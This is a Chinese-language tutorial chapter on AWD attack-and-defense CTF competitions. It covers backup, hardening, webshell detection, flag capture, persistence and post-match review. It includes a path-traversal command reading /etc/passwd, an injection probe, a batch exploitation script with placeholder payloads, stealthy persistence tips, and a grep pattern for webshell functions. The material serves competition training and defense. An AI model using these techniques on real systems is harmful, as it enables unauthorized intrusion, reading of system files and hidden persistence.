AWD
========================================

本节导学
----------------------------------------
学完这一节，你能在一场 AWD（Attack With Defense）对抗中跑完闭环：开赛十分钟内完成备份与加固，中盘靠通杀漏洞批量拿分，同时守住自己的 Flag 不被取走，收尾时能说清每个失分点对应哪个入口。
前置知识：``lab`` 一节的靶场搭建、``vuln`` 章的常见 Web 漏洞、Linux 基本运维命令。
真实工作里，AWD 训练的正是两件事：对同构系统的批量处置能力，以及压力下“先恢复服务、再查原因”的次序感。

赛制与得分
----------------------------------------
每队一到多台同构靶机，跑同样的服务，Flag 按固定周期刷新并写入指定位置。得分来自两头：攻破他队服务拿 Flag（攻击分），保住自己的 Flag（防守分）。
类比：一条街上的同款保险柜，锁芯全一样。你研究出一个开法就能开完整条街，别人研究出来也能开你的。
因果链：同构意味着一个漏洞对所有对手成立，所以通杀最划算；Flag 定期刷新意味着通道必须可复用；服务不可用要扣分，所以任何动作先问“会不会把服务弄挂”。

分工
----------------------------------------
四人小队是常见配置，角色开赛前定好，开赛后分工一定乱。

- 攻击手：找通杀漏洞、写利用、验证可用性。
- 防守手：备份、加固、打补丁、盯文件完整性。
- 脚本手：批量利用与提交，负责限速与重试。
- 信息手：看访问日志，判断谁在打我们、打到哪一步。

分步实操
----------------------------------------
**Step 1 开局十分钟：先备份再动手**

做什么：任何加固动作之前，先留下可回滚的副本。

::

    ts=$(date +%H%M); mkdir -p /root/bak/$ts
    tar -czf /root/bak/$ts/site.tar.gz /var/www/html
    mysqldump --all-databases --single-transaction > /root/bak/$ts/db.sql
    sha256sum /root/bak/$ts/* > /root/bak/$ts/SHA256

应看到：``/root/bak/HHMM/`` 下三个文件，哈希可校验。判读：备份放进 Web 根目录等于把源码送给对手；没备份就改配置，服务起不来只能等扣分。

**Step 2 加固：改默认、关多余、限权限**

做什么：用最小改动换最大收益。

::

    mysql -uroot -p'OLD_PASS' -e "ALTER USER 'root'@'localhost' IDENTIFIED BY 'NEW_PASS';"
    chmod -R 0555 /var/www/html/uploads
    iptables -A INPUT -p tcp --dport 3306 ! -s 127.0.0.1 -j DROP

应看到：``ss -antp`` 里不再有对外监听的数据库端口，上传目录无执行位。判读：改完立刻用浏览器探活；加固把服务弄挂，失分比被打还快。

**Step 3 打补丁与排查后门**

做什么：先封最常见入口，再查是否已有 webshell。

::

    grep -rInE "eval\(|assert\(|base64_decode|shell_exec" /var/www/html --include=*.php | grep -v vendor | head

应看到：若干可疑文件，带路径与行号。判读：对照业务代码确认，用修改时间区分“赛前预置”与“对手刚写入”；上传目录若仍可执行 PHP，先关掉再谈其它。

**Step 4 打点：验证通杀漏洞**

做什么：用最短路径确认“这个洞对所有队都成立”。

::

    curl -s -o /dev/null -w "%{http_code}\n" "http://TARGET/ENDPOINT?PARAM=1%27"
    curl -s "http://TARGET/download?file=../../../../etc/passwd" | head -3

应看到：第一条返回异常状态码或明显不同的响应，第二条直接打印系统用户。判读：响应无法区分成功与失败，说明 payload 或注入点不对，先小范围试，别把错误 payload 铺满全场。

**Step 5 取 Flag 与提交**

做什么：把“能打”变成“能得分”，并且不重复提交。

::

    f=$(curl -s "http://TARGET/ENDPOINT?PARAM=PAYLOAD" | grep -Eo "flag\{[^}]+\}")
    [ -n "$f" ] && curl -s -X POST "http://SUBMIT_HOST/api/flag" -d "flag=$f&token=TOKEN"

应看到：提交接口返回成功。判读：先手工打一队确认能拿到，再批量；取不到说明 Flag 位置变了，回到信息收集重新定位。

**Step 6 权限维持**

做什么：对手会修补你的入口，通道必须有备份。

- 两条独立入口，例如 Web 侧与数据库侧，避免一条被封全线失效。
- 定时回连，间隔带抖动，避免固定节拍被识别。
- 不在 Web 根目录留明显命名，落地文件记进本地清单。
- 只在赛题范围内维持，不碰裁判机与其它基础设施。

应看到：两条通道都能独立取到 Flag。判读：只能成功一次，说明通道依赖会被修补的漏洞。

**Step 7 自动化脚本**

做什么：把人从重复点击里解放出来，同时控制风险。

::

    import concurrent.futures as cf, requests, time
    TARGETS = ["10.0.0.11", "10.0.0.12"]
    THREADS, RATE, RESULT_LOG = 8, 5, "flag.log"
    s = requests.Session(); s.headers.update({"User-Agent": "Mozilla/5.0"})

    def hit(host):
        try:
            r = s.get(f"http://{host}/ENDPOINT?PARAM=PAYLOAD", timeout=5)
            if "flag{" in r.text:
                open(RESULT_LOG, "a").write(f"{host}\t{time.time()}\n")
        except Exception as e:
            open(RESULT_LOG, "a").write(f"{host}\tERR\t{e}\n")

    with cf.ThreadPoolExecutor(THREADS) as ex:
        for _ in ex.map(hit, TARGETS):
            time.sleep(1 / RATE)

应看到：``flag.log`` 一行一条，错误单独记录。判读：并发过高会打挂服务并触发封禁，``RATE`` 是保命参数，不是可选项。

**Step 8 复盘**

做什么：查清失分原因，而不是只记住名次。

::

    awk "{print $7}" /var/log/nginx/access.log | sort | uniq -c | sort -rn | head -15
    find /var/www/html -type f -newermt "-6 hours" -printf "%TY-%Tm-%Td %TH:%TM %p\n" | sort

应看到：被高频请求的路径与被改动的文件清单。判读：命中次数最高的路径往往就是失分入口；文件时间集中在某一段，说明对手在那一窗口批量写入。

分析判读
----------------------------------------
成功判据：服务全程可用、Flag 未被取走、攻击分稳定增长、复盘能指出每个失分点的入口。
失败时先查三件事：加固是否把服务改挂（先探活）；备份能否恢复（赛前验证一次）；批量脚本是否误伤自己（限速与并发）。
判读尺度：被拿 Flag 优先怀疑“加固前已有后门”与“上传目录可执行”；拿不到分优先怀疑“漏洞只对部分队伍成立”。

常见失误
----------------------------------------
- 先加固后备份：改坏无法回滚，只能看着扣分。
- 全队都在攻击：没人盯日志，被打穿十几分钟才发现。
- 脚本并发过高：目标被打挂，自己被判宕机。
- 通道只有一条：被修补后整场没有得分手段。
- 只加固不监控：被打穿也不知道，复盘时才发现失分早于预期。

练习
----------------------------------------
1. 写一个三十秒内可执行的备份脚本，包含站点、数据库与哈希。
2. 用一条命令找出站点目录里最近六小时被写入的文件，并说明如何判断是否可疑。
3. 给 Step 7 的脚本加两项能力：失败重试与 Flag 去重。
4. 组合题：第三十分钟己方被打穿，同时攻击脚本全部超时。写出排查顺序与恢复动作。

小结
----------------------------------------
赛制是“同构通杀 + 持续防守”，判据是服务可用性与得分速率，动作是开局备份、最小改动加固、通杀验证后再批量、全程限速。

参考链接
----------------------------------------
- `OWASP Top 10 <https://owasp.org/www-project-top-ten/>`_
- `Vulhub <https://github.com/vulhub/vulhub>`_
- `MITRE ATT&CK <https://attack.mitre.org/>`_